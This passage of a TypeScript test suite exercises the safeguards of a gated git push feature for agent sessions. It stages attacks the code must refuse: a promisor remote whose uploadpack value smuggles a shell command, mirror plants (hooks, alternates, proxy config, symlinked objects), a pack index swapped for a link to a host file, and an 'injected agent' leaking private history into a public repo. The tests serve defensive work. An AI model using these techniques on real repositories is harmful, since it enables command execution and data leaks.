    const spawned = Bun.spawnSync(["git", "-C", sc.dir, "mktree"], { stdin: Buffer.from(`100644 blob ${blob}\tconfig\n`), env: { PATH: "/usr/bin:/bin", HOME: sc.dir, GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "/dev/null" } });
    const sub = spawned.stdout.toString().trim();
    const top = Bun.spawnSync(["git", "-C", sc.dir, "mktree"], { stdin: Buffer.from(`040000 tree ${sub}\t.GIT\n`), env: { PATH: "/usr/bin:/bin", HOME: sc.dir, GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "/dev/null" } }).stdout.toString().trim();
    const c = gitIn(sc.dir, ["commit-tree", top, "-p", "HEAD", "-m", "evil"]).trim();
    gitIn(sc.dir, ["update-ref", "refs/heads/feat", c]);
    expect(await code(ready(sc))).toBe("push_bad_objects");
    expect(remoteHead(sc, "feat")).toBe("");
    expect(readdirSync(join(data, "push", "tmp"))).toEqual([]);
    const mirror = join(data, "push", sc.pid, "acme__fsck.git");
    expect(readdirSync(join(mirror, "objects", "pack")).filter((x) => !/^pack-[0-9a-f]{40}\.(pack|idx)$/.test(x))).toEqual([]);
  }, 60000);

  test("borrowing between targets (review B1): a private A's history never reaches a public B through a shallow commit", async () => {
    const a = scenario("private-a");
    writeFileSync(join(ghDir, "fake", "repo-acme_private-a"), JSON.stringify({ full_name: "acme/private-a", private: true, permissions: { push: true }, default_branch: "main" }));
    const secretBlob = `the private file ${TAG}\n`;
    // A's tip (on A's GitHub) holds a private file
    const aw = join(tmp, "a-work");
    gitIn(tmp, ["clone", "-q", remote.path("acme/private-a"), aw]);
    writeFileSync(join(aw, "private.txt"), secretBlob);
    gitIn(aw, ["add", "private.txt"]);
    gitIn(aw, ["commit", "-qm", "private"]);
    gitIn(aw, ["push", "-q", "origin", "main"]);
    const aHead = gitIn(aw, ["rev-parse", "HEAD"]).trim();
    // the injected agent points origin at A and has the owner preview (A's objects reach A's mirror), then cancels
    commit(a, "x", "x\n");
    const pa = await ready(a);
    expect(pa.private).toBe(true);
    await push.request(a.sid, { action: "cancel", token: pa.token });
    // then points origin at B (public, the same project) and makes a commit whose parent is A's tip, shallow
    const bRepo = "acme/public-b";
    remote.repo(bRepo);
    gitIn(a.dir, ["push", "-q", remote.path(bRepo), "main"]);
    gitIn(a.dir, ["remote", "set-url", "origin", `https://github.com/${bRepo}.git`]);
    // (the folder is A's clone: it has A's tip; the new commit's parent is that tip, the commit itself made shallow, so
    // the bundle carries the commit alone and leans on the mirror for A's history: probe1's shape)
    gitIn(a.dir, ["fetch", "-q", remote.path("acme/private-a"), "main"]);
    const tree = gitIn(a.dir, ["rev-parse", "main^{tree}"]).trim();
    const evil = gitIn(a.dir, ["commit-tree", tree, "-p", aHead, "-m", "borrow"]).trim();
    gitIn(a.dir, ["update-ref", "refs/heads/feat", evil]);
    writeFileSync(join(a.dir, ".git", "shallow"), `${evil}\n`);
    const t: any = await push.request(a.sid, { action: "preview" });
    expect(t.preview).toMatchObject({ stage: "target", target: "first", repo: bRepo }); // (A was previewed, never pushed: no record)
    expect(await code(push.request(a.sid, { action: "preview", token: t.preview.token, retype: bRepo }))).toBe("push_bad_objects");
    expect(logs.some((l) => l.startsWith("push: bundle fetch failed"))).toBe(true); // (B's own mirror lacks A's objects: the jail's fetch fails)
    expect(remoteHead({ ...a, repo: bRepo }, "feat")).toBe("");
    const blobId = Bun.spawnSync(["git", "hash-object", "--stdin"], { stdin: Buffer.from(secretBlob) }).stdout.toString().trim();
    expect(() => gitIn(remote.path(bRepo), ["cat-file", "-e", blobId])).toThrow();
    // B's mirror never held A's objects
    expect(() => gitIn(join(data, "push", a.pid, "acme__public-b.git"), ["cat-file", "-e", aHead])).toThrow();
  }, 60000);

  test("a promisor remote in the project is never fetched from lazily (GIT_NO_LAZY_FETCH in the project's git)", async () => {
    const sc = scenario("lazy");
    const marker = join(sc.dir, "lazy-marker");
    commit(sc, "l", "l\n");
    gitIn(sc.dir, ["config", "core.repositoryformatversion", "1"]);
    gitIn(sc.dir, ["config", "extensions.partialClone", "lazy"]);
    gitIn(sc.dir, ["config", "remote.lazy.url", join(sc.dir, ".git")]);
    gitIn(sc.dir, ["config", "remote.lazy.promisor", "true"]);
    gitIn(sc.dir, ["config", "remote.lazy.uploadpack", `touch ${marker}; git-upload-pack`]);
    // the remote's default branch has a commit the folder lacks: the project git's cat-file -e on it must not fetch lazily
    const w = join(tmp, "lazy-work");
    gitIn(tmp, ["clone", "-q", remote.path(sc.repo), w]);
    writeFileSync(join(w, "m"), "m\n");
    gitIn(w, ["add", "m"]);
    gitIn(w, ["commit", "-qm", "m"]);
    gitIn(w, ["push", "-q", "origin", "main"]);
    // (the folder lacks GitHub's new main: nothing excluded, a whole bundle; still a preview)
    expect((await ready(sc)).stage).toBe("ready");
    expect(existsSync(marker)).toBe(false);
  }, 60000);

  test("the mirror: planted files make it again before a host step, nothing is written outside it; a worktree session; a same-named tag", async () => {
    const sc = scenario("plant");
    commit(sc, "a", "a\n");
    await pushIt(sc, await ready(sc));
    const mirror = join(data, "push", sc.pid, "acme__plant.git");
    const outside = join(tmp, "outside");
    mkdirSync(outside, { recursive: true });
    for (const plant of [
      () => mkdirSync(join(mirror, "hooks")),
      () => writeFileSync(join(mirror, "objects", "info", "alternates"), `${outside}\n`),
      () => writeFileSync(join(mirror, "config"), `${MIRROR_CONFIG}[http "${remote.base}"]\n\tproxy = http://127.0.0.1:9\n`),
      () => { rmSync(join(mirror, "objects"), { recursive: true }); symlinkSync(outside, join(mirror, "objects")); },
      () => writeFileSync(join(mirror, "objects", "pack", `pack-${H}.bitmap`), ""),
      () => writeFileSync(join(mirror, "objects", "info", "commit-graph"), ""),
    ]) {
      plant();
      commit(sc, `f${Math.random()}`, "x\n");
      // (Stage 7.8e: a preview is the host step that makes the mirror again; one push after all six, not one each)
      await ready(sc);
      expect(readdirSync(outside)).toEqual([]);
      expect(readFileSync(join(mirror, "config"), "utf8")).toBe(MIRROR_CONFIG);
    }
    const last = await ready(sc);
    await pushIt(sc, last);
    expect(remoteHead(sc, "feat")).toBe(last.sha);
    expect(readdirSync(outside)).toEqual([]);
    expect(logs.filter((l) => l.startsWith(`push: mirror of project ${sc.pid} made again`)).length).toBe(6);
    // a worktree session (review B11a): that worktree's branch, not the project root's HEAD
    const wt = join(sc.dir, ".wt", "w1");
    gitIn(sc.dir, ["worktree", "add", "-q", "-b", "wt-branch", wt, "main"]);
    writeFileSync(join(wt, "w"), "w\n");
    gitIn(wt, ["add", "w"]);
    gitIn(wt, ["commit", "-qm", "in the worktree"]);
    const wsha = gitIn(wt, ["rev-parse", "HEAD"]).trim();
    const wpush = createPush({
      enabled: () => true, gitHost, gh, dataDir: data, now: () => clock,
      session: async () => ({ sub: false, occupied: () => false }),
      folderOf: async () => ({ pid: sc.pid, runner: runners.get({ id: sc.pid, path: sc.dir }), cwd: wt }),
    });
    const pw: any = await wpush.request("199", { action: "preview" }).finally(() => wpush.stop());
    expect(pw.preview).toMatchObject({ stage: "ready", branch: "wt-branch", sha: wsha });
    // a tag with the branch's name (review B8)
    gitIn(sc.dir, ["tag", "feat", "main"]);
    commit(sc, "t", "t\n");
    expect((await ready(sc)).branch).toBe("feat");
  }, 90000);

  test("the remote changed between preview and push (reviews A6 / B10); a renamed repository; too large; signed out", async () => {
    const sc = scenario("race");
    commit(sc, "a", "a\n");
    const pv = await ready(sc);
    gitIn(remote.path(sc.repo), ["branch", "feat", "main"]);
    expect(await code(pushIt(sc, pv))).toBe("push_remote_changed");
    expect(remoteHead(sc, "feat")).toBe(gitIn(remote.path(sc.repo), ["rev-parse", "main"]).trim());
    const mv = scenario("moved");
    commit(mv, "a", "a\n");
    writeFileSync(join(ghDir, "fake", "repo-acme_moved"), JSON.stringify({ full_name: "acme/renamed", permissions: { push: true }, default_branch: "main" }));
    expect(await code(ready(mv))).toBe("push_moved");
    writeFileSync(join(ghDir, "fake", "repo-acme_moved"), JSON.stringify({ full_name: "acme/moved", permissions: { push: false }, default_branch: "main" }));
    expect(await code(ready(mv))).toBe("push_no_access");
    writeFileSync(join(ghDir, "fake", "repo-acme_moved"), JSON.stringify({ full_name: "acme/moved", permissions: { push: true }, default_branch: "main", archived: true }));
    expect(await code(ready(mv))).toBe("push_archived");
    writeFileSync(join(ghDir, "fake", "repo-acme_moved"), JSON.stringify({ full_name: "acme/moved", permissions: { push: true }, default_branch: "main", size: 3 * 1024 * 1024 }));
    const before = spawns.length;
    expect(await code(ready(mv))).toBe("push_too_large");
    expect(spawns.length).toBe(before); // before any host git (review P3)
    rmSync(join(ghDir, "fake", "repo-acme_moved"));
    writeFileSync(join(ghDir, "fake", "token"), "wrong");
    try { expect(await code(ready(mv))).toBe("push_gh_signed_out"); } finally { rmSync(join(ghDir, "fake", "token")); }
  }, 60000);

  test("the gates: the switch, a subagent's or a busy session, the shared gh checks (gh's config), the budget, expiry, a cancel, an abort", async () => {
    const sc = scenario("gates");
    commit(sc, "a", "a\n");
    on = false;
    expect(await code(ready(sc))).toBe("push_off");
    on = true;
    sc.sub = true;
    expect(await code(ready(sc))).toBe("push_subagent");
    sc.sub = false;
    sc.busy = true;
    expect(await code(ready(sc))).toBe("push_busy");
    sc.busy = false;
    const before = spawns.length;
    // (Stage 6.5j, D354: no project list any more; gh's config sending its requests to a socket still stops it)
    writeFileSync(join(ghDir, "config.yml"), "http_unix_socket: /nowhere/s.sock\n");
    try { expect(await code(ready(sc))).toBe("gh_unsafe_config"); } finally { rmSync(join(ghDir, "config.yml")); }
    expect(spawns.length).toBe(before);
    // expiry (the clock), then cancel
    const pv = await ready(sc);
    clock += 11 * 60_000;
    expect(await code(pushIt(sc, pv))).toBe("push_expired");
    clock -= 11 * 60_000;
    const pv2 = await ready(sc);
    expect(await push.cancel(sc.sid, pv2.token)).toEqual({ ok: true, cancelled: true });
    expect(await code(pushIt(sc, pv2))).toBe("push_no_preview");
    // an abort while GitHub is slow: what runs is killed, nothing is left
    remote.delayMs = 3000;
    const ac = new AbortController();
    const t: any = await push.request(sc.sid, { action: "preview" });
    const p = push.request(sc.sid, { action: "preview", token: t.preview.token, retype: sc.repo }, { signal: ac.signal });
    const pushRuns = () => poll("a push- process group", () => readdirSync(join(runDir, "pgids")).some((x) => x.startsWith("push-")), { ms: 5000, every: 10 });
    await pushRuns();
    ac.abort();
    const t0 = Date.now();
    expect(await code(p)).toMatch(/^other: /);
    remote.delayMs = 0;
    expect(Date.now() - t0).toBeLessThan(3000);
    expect(readdirSync(join(runDir, "pgids")).filter((x) => x.startsWith("push-"))).toEqual([]);
    expect(readdirSync(join(data, "push", "tmp"))).toEqual([]);
    // a push in flight is not stopped by a newer preview of the same session (only by its own request)
    const pv3 = await ready(sc);
    remote.delayMs = 400;
    const inflight = pushIt(sc, pv3);
    await pushRuns();
    const second = await code(push.request(sc.sid, { action: "preview" }));
    // (Stage 10.6ax) GitHub slow only while the newer preview runs: the push's later requests are not held 400 ms each
    // (about six of them: 2.6 s of the test, Linux)
    remote.delayMs = 0;
    expect(["ok", "push_running"]).toContain(second);
    expect(await code(inflight)).toBe("ok");
    expect(remoteHead(sc, "feat")).toBe(pv3.sha);
    expect(JSON.parse(readFileSync(join(data, "push.json"), "utf8")).projects[sc.pid].branches.map((b: any) => b.name)).toEqual(["feat"]);
    commit(sc, "b", "b\n"); // (something new for the budget's previews)
    // the budget (a push instance of its own with 2 an hour)
    const tight = createPush({ enabled: () => true, gitHost, gh, dataDir: data, perHour: 2, now: () => clock, session: async () => ({ sub: false, occupied: () => false }), folderOf: async () => ({ pid: sc.pid, runner: runners.get({ id: sc.pid, path: sc.dir }), cwd: sc.dir }) });
    try {
      const go = async () => { const t: any = await tight.request(sc.sid, { action: "preview" }); return t.preview.stage === "ready" ? t : tight.request(sc.sid, { action: "preview", token: t.preview.token, retype: sc.repo }); };
      await go();
      await go();
      const busy = await go().catch((e) => e);
      expect([busy.code, busy.status, busy.params.retryAfter > 0]).toEqual(["push_gh_busy", 429, true]);
    } finally { tight.stop(); }
    // bad requests
    for (const b of [{}, { action: "x" }, { action: "push" }, { action: "push", token: "t", sha: "HEAD" }, { action: "preview", remote: "evil" }, { action: "push", token: "t", sha: H, acks: ["all"] }]) {
      expect(await code(push.request(sc.sid, b))).toBe("bad_push");
    }
  }, 60000);

  test("review fixes: CI entries as links, a slow stage 2 outlives the preview time, jail timeouts, a push whose answer was cut off, the index read before the jail runs again, refs of a refused preview", async () => {
    const mirrorRefs = (sc: Sc) => gitIn(join(data, "push", sc.pid, `acme__${sc.name}.git`), ["for-each-ref", "--format=%(refname)", `refs/piayn/s${sc.sid}/`]).trim();
    // .github/workflows as a link to another folder, and .github itself a link: refused like the folder's files (decision 4)
    const l1 = scenario("cilink");
    mkdirSync(join(l1.dir, "ci", "workflows"), { recursive: true });
    writeFileSync(join(l1.dir, "ci", "workflows", "x.yml"), "on: push\n");
    mkdirSync(join(l1.dir, ".github"), { recursive: true });
    symlinkSync("../ci/workflows", join(l1.dir, ".github", "workflows"));
    gitIn(l1.dir, ["add", "-A"]);
    gitIn(l1.dir, ["commit", "-qm", "ci through a link"]);
    const e1 = await ready(l1).catch((e) => e);
    expect([e1.code, e1.params]).toEqual(["push_ci_files", { paths: [".github/workflows"] }]);
    // (a refused preview's refs left the mirror under the lock)
    expect(mirrorRefs(l1)).toBe("");
    const l2 = scenario("cilink2");
    mkdirSync(join(l2.dir, "gh2", "workflows"), { recursive: true });
    writeFileSync(join(l2.dir, "gh2", "workflows", "x.yml"), "on: push\n");
    symlinkSync("gh2", join(l2.dir, ".github"));
    gitIn(l2.dir, ["add", "-A"]);
    gitIn(l2.dir, ["commit", "-qm", "ci through a folder link"]);
    expect(await code(ready(l2))).toBe("push_ci_files");

    // a push instance on a wrapped host git: slow jail steps, a push step whose answer is cut off, a jail that swaps q's index
    // (FX19) expiry on its own clock: the 20 ms timer reads it, real time never expires a preview here
    const PREVIEW = 60_000, TICK = 20;
    let c2 = Date.now(), slow = false, cutPush = false;
    let afterJail: ((step: string, q: string) => void) | undefined;
    const stdins: string[] = [];
    const wrapped = { ...gitHost, check: gitHost.check, url: gitHost.url,
      host: async (step: any, args: any, r: any) => {
        const out = await gitHost.host(step, args, r);
        if (step === "push" && cutPush) { cutPush = false; throw new DOMException("aborted", "AbortError"); }
        return out;
      },
      jail: async (step: any, args: any, r: any) => {
        // stage 2 outlives the preview's time on the clock, and the timer runs meanwhile (its interval, set before this sleep, comes first)
        if (slow) { slow = false; c2 += 3 * PREVIEW; await Bun.sleep(3 * TICK); }
        if (step === "packIndex") stdins.push(Buffer.from(r.stdin).toString("latin1"));
        const out = await gitHost.jail(step, args, r);
        afterJail?.(step, r.q);
        return out;
      } };
    const p2 = createPush({
      enabled: () => true, gitHost: wrapped as any, gh, dataDir: data, perHour: 10_000, previewMs: PREVIEW, tickMs: TICK, now: () => c2,
      session: async (sid) => { const s = [...scs.values()].find((x) => x.sid === sid)!; return { sub: false, occupied: () => false, conv: { submit: async (x: any) => { s.entries.push(x); } } }; },
      folderOf: async (sid) => { const s = [...scs.values()].find((x) => x.sid === sid)!; return { pid: s.pid, runner: runners.get({ id: s.pid, path: s.dir }), cwd: s.dir }; },
    });
    try {
      const sc = scenario("review");
      commit(sc, "a", "a\n");
      // stage 2 runs longer than the preview's time: the timer leaves it alone, the ready preview gets its own expiry
      // (a target stage waits its own time: typed too late, it is gone)
      const late: any = await p2.request(sc.sid, { action: "preview" });
      c2 += PREVIEW + 1;
      await Bun.sleep(3 * TICK); // (a tick: the timer drops it)
      expect(await code(p2.request(sc.sid, { action: "preview", token: late.preview.token, retype: sc.repo }))).toBe("push_no_preview");
      const t2: any = await p2.request(sc.sid, { action: "preview" });
      slow = true;
      const t0 = c2;
      const pv: any = ((await p2.request(sc.sid, { action: "preview", token: t2.preview.token, retype: sc.repo })) as any).preview;
      expect(slow).toBe(false);
      expect(c2 - t0).toBeGreaterThan(PREVIEW);
      expect(pv.stage).toBe("ready");
      expect(pv.expiresAt).toBe(c2 + PREVIEW);
      // the push step's answer cut off after GitHub took it: recorded as pushed (note, push.json), not a failure
      cutPush = true;
      expect(await code(p2.request(sc.sid, { action: "push", token: pv.token, sha: pv.sha, acks: pv.needs.acks }))).toBe("ok");
      expect(remoteHead(sc, "feat")).toBe(pv.sha);
      expect(JSON.parse(readFileSync(join(data, "push.json"), "utf8")).projects[sc.pid].branches.map((b: any) => b.sha)).toEqual([pv.sha]);
      expect(sc.entries.at(-1).entry.kind).toBe(PUSH_ENTRY_KIND);
      // a jail that makes q's index a link to a host file after the bundle fetch: the host read its bytes before
      const hostFile = join(tmp, "host-file.txt");
      writeFileSync(hostFile, "HOST-FILE-CONTENT\n");
      commit(sc, "b", "b\n");
      afterJail = (step, q) => {
        if (step !== "objects") return; // (the last jail step before the index is handed to show-index)
        const pd = join(q, "objects", "pack");
        const idx = readdirSync(pd).find((x) => x.endsWith(".idx"));
        if (!idx) return;
        rmSync(join(pd, idx));
        symlinkSync(hostFile, join(pd, idx));
      };
      expect(await code(p2.request(sc.sid, { action: "preview" }).then((x: any) => x.preview.stage === "ready" ? x : p2.request(sc.sid, { action: "preview", token: x.preview.token, retype: sc.repo })))).toBe("push_bad_objects");
      afterJail = undefined;
      expect(stdins.length).toBeGreaterThan(0);
      expect(stdins.some((x) => x.includes("HOST-FILE-CONTENT"))).toBe(false);
      expect(mirrorRefs(sc)).toBe("");
    } finally { p2.stop(); }

    // a jail step out of time: git failed (502), not the agent's objects (422)
    const quick = createGitHost({ dataDir: data, runDir, checks, env: from, remote: gitRemote(remote.base), timeouts: { fetchBundle: 1 } });
    const p3 = createPush({ enabled: () => true, gitHost: quick, gh, dataDir: data, perHour: 10_000, session: async () => ({ sub: false, occupied: () => false }), folderOf: async (sid) => { const s = [...scs.values()].find((x) => x.sid === sid)!; return { pid: s.pid, runner: runners.get({ id: s.pid, path: s.dir }), cwd: s.dir }; } });
    try {
      const sc = scenario("slowjail");
      commit(sc, "a", "a\n");
      const t: any = await p3.request(sc.sid, { action: "preview" });
      const e = await p3.request(sc.sid, { action: "preview", token: t.preview.token, retype: sc.repo }).catch((x) => x);
      expect([e.code, e.status]).toEqual(["push_failed", 502]);
    } finally { p3.stop(); }
  }, 90000);

  test("a removed project's mirrors and record go; the start sweep keeps them when the project list could not be read", async () => {
    const sc = scenario("removed");
    commit(sc, "a", "a\n");
    await pushIt(sc, await ready(sc));
    expect(existsSync(join(data, "push", sc.pid))).toBe(true);
    mkdirSync(join(data, "push", "pzzzzzzzzzz"), { recursive: true });
    writeFileSync(join(data, "push", "tmp", "left.bundle"), "");
    push.sweep(new Set([sc.pid]), true);
    expect(existsSync(join(data, "push", "pzzzzzzzzzz"))).toBe(true);
    expect(readdirSync(join(data, "push", "tmp"))).toEqual([]);
    const keep = new Set([...scs.values()].map((s) => s.pid));
    push.sweep(keep, false);
    expect(existsSync(join(data, "push", "pzzzzzzzzzz"))).toBe(false);
    expect(existsSync(join(data, "push", sc.pid, "acme__removed.git"))).toBe(true);
    push.projectRemoved(sc.pid);
    expect(existsSync(join(data, "push", sc.pid))).toBe(false);
    expect(JSON.parse(readFileSync(join(data, "push.json"), "utf8")).projects[sc.pid]).toBeUndefined();

    // (RV2 #11) the project removed while its push runs (here: once GitHub took it, before the record): the push writes
    // its record again; the next start's sweep drops it
    let onDrop: (() => void) | undefined;
    const racy = { ...gitHost, host: (async (step, ...rest) => { if (step === "dropRefs" && onDrop) { const f = onDrop; onDrop = undefined; f(); } return gitHost.host(step, ...rest); }) as typeof gitHost.host };
    const p4 = createPush({ enabled: () => true, gitHost: racy, gh, dataDir: data, perHour: 10_000, session: async () => ({ sub: false, occupied: () => false }), folderOf: async (sid) => { const s = [...scs.values()].find((x) => x.sid === sid)!; return { pid: s.pid, runner: runners.get({ id: s.pid, path: s.dir }), cwd: s.dir }; } });
    try {
      const r = scenario("removedmid");
      commit(r, "a", "a\n");
      const t: any = await p4.request(r.sid, { action: "preview" });
      const pv: any = ((await p4.request(r.sid, { action: "preview", token: t.preview.token, retype: r.repo })) as any).preview;
      onDrop = () => p4.projectRemoved(r.pid);
      expect(await code(p4.request(r.sid, { action: "push", token: pv.token, sha: pv.sha, acks: pv.needs.acks }))).toBe("ok");
      expect(onDrop).toBeUndefined();
      p4.sweep(new Set([...scs.values()].filter((s) => s !== r).map((s) => s.pid)), false);
      expect(JSON.parse(readFileSync(join(data, "push.json"), "utf8")).projects[r.pid]).toBeUndefined();
    } finally { p4.stop(); }
  }, 60000);
});
